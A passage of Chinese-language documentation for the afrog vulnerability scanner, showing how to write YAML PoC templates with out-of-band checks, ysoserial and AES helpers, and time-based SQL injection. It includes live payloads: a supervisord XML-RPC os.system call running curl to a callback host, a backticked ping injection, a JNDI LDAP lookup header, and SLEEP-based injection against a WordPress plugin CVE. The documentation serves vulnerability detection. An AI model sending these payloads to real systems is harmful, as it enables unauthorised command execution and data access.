- 命中后终端输出与报告里会展示 `oob_evidence`，方便复核与留证

#### OOB HTTP

```yaml
id: oob-http-demo

info:
  name: OOB HTTP Demo
  author: zan8in
  severity: info
rules:
  r0:
    request:
      method: POST
      path: /rce.php
      body: |
        <?xml version="1.0"?>
        <methodCall>
          <methodName>supervisor.supervisord.options.warnings.linecache.os.system</methodName>
          <params>
          <param>
          <string>curl {{oob.HTTP}}</string>
          </param>
          </params>
        </methodCall>
    expression: oobCheck(oob.ProtocolHTTP, 3)
expression: r0()
```

请求包

```
POST /rce.php HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1985.67 Safari/537.36
Content-Type: application/x-www-form-urlencoded

<?xml version="1.0"?>
<methodCall>
  <methodName>supervisor.supervisord.options.warnings.linecache.os.system</methodName>
  <params>
  <param>
  <string>curl http://36sSyqGPGpMZ.xxyy.dnslogxx.sh</string>
  </param>
  </params>
</methodCall>
```

#### OOB DNS

```yaml
id: oob-dns-demo

info:
  name: OOB DNS Demo
  author: zan8in
  severity: info
rules:
  r0:
    request:
      method: GET
      path: /cmd=`ping {{oob.DNS}}`
    expression: oobCheck(oob.ProtocolDNS, 5)
expression: r0()
```

请求包

```
GET /cmd=`ping 36sSyqGPGpMZ.xxyy.dnslogxx.sh` HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36
```

#### OOB JNDI

```yaml
id: oob-jndi-demo

info:
  name: OOB JNDI Demo
  author: zan8in
  severity: info
rules:
  r0:
    request:
      method: GET
      path: /websso/SAML2/SSO/vsphere.local?SAMLRequest=
      headers:
        X-Forwarded-For: "${jndi://{{oob.DNS}}}"
    expression: oobCheck(oob.ProtocolDNS, 5)
expression: r0()
```

请求包

```
GET /websso/SAML2/SSO/vsphere.local?SAMLRequest= HTTP/1.1
Host: 192.168.66.166
X-Forwarded-For: ${jndi:ldap://x.x.x.x:1389/QW5qJX3cb16PKivauJxyWl}
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.77 Safari/537.36
```

### Ysoserial

用于生成 Java 反序列化 payload

基本用法

```
ysoserial(payload, command, encode)
```

payload: 攻击载荷，[支持 payload 列表](https://github.com/zan8in/afrog/blob/main/pkg/utils/ysoserial.go)

command: 执行的命令，比如 xxx.dnslog.cn

encode: 加密方法，目前支持：base64 和 hex

参考示例

[CVE-2023-49070](https://github.com/zan8in/afrog/blob/46404e7527ca8d5752a9679ce13c83f7fd7b9e5b/pocs/afrog-pocs/CVE/2023/CVE-2023-49070.yaml#L2)、[CVE-2021-29200](https://github.com/zan8in/afrog/blob/46404e7527ca8d5752a9679ce13c83f7fd7b9e5b/pocs/afrog-pocs/CVE/2021/CVE-2021-29200.yaml)

### AesCBC

用于 aes cbc 加密的 PoC

基本用法

```
aesCBC(text,key,iv)
```

text: 被加密的字符串

key: 加密 key

iv: 加密 iv

返回加密结果

参考示例

[CVE-2023-20888](https://github.com/zan8in/afrog/blob/46404e7527ca8d5752a9679ce13c83f7fd7b9e5b/pocs/afrog-pocs/CVE/2023/CVE-2023-20888.yaml)

### AesECB

用于 AES ECB 加密。`aesECB` 会自动进行 PKCS padding，返回 bytes（密文字节）；如果需要自定义 padding 或不 padding，可以用 `aesECBNoPad`。

基本用法

```
aesECB(text, key)
aesECBNoPad(text, key)
```

说明：`aesECBNoPad` 要求 `text` 长度是 16 的倍数，通常配合 `pkcs7Pad(..., 16)` 或 `zeroPad(..., 16)` 使用。

常见用法（输出 hex 大写）

```
toUpper(hex(aesECB("hello", "0123456789abcdef")))
```

常见用法（自定义 padding：先 pad，再 no-pad 加密）

```
toUpper(hex(aesECBNoPad(pkcs7Pad("hello", 16), "0123456789abcdef")))
```

<a id="manual-verification"></a>

### 需要人工验证

虽然不完全确定是漏洞，但仍希望编写针对该潜在漏洞的 POC，并在 POC 中加入提示（tips）注释以便理解。
基本用法

```
extractors:
  - type: word
    extractor:
      tips: "需要进行人工核查 (Manual verification is required)"
```

<img src="https://github.com/zan8in/afrog/blob/main/images/verification-is-needed.png" >

<a id="sql-blind"></a>

### SQL 盲注

通过响应时间来判断是否存在 SQL 注入漏洞。

基本语法

```
response.latency <= 12000
```

确定响应时间的阈值分别为 12000 毫秒（即 12 秒）和 6000 毫秒（即 6 秒）。当两次请求均满足这些时间条件时，视为第一轮验证通过。整个验证过程需至少进行两轮。

以下示例展示了如何进行两轮盲注验证。

```yaml
id: CVE-2024-1061

info:
  name: WordPress HTML5 Video Player SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: "wordpress" && body="html5-video-player"
  reference:
    - https://mp.weixin.qq.com/s/CqxyVUaSEwgjrCA8aLKQpg
  tags: cve,cve2024,wordpress,sqli
  created: 2024/02/21

rules:
  r0:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(10)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r1:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(6)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
  r2:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(10)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r3:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(6)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
extractors:
  - type: word
    extractor:
      latency1: "6s"
      latency2: "10s"
expression: r0() && r1() && r2() && r3()
```

<a id="validate-arg"></a>

### -validate 参数
验证 PoC 文件的有效性和语法正确性

基本用法

```
afrog -validate /path/to/poc/file.yaml
```

验证单个 PoC 文件

```
afrog -validate pocs/cve-2024-1061.yaml
```

验证整个目录下的所有 PoC 文件
```
afrog -validate pocs/
```
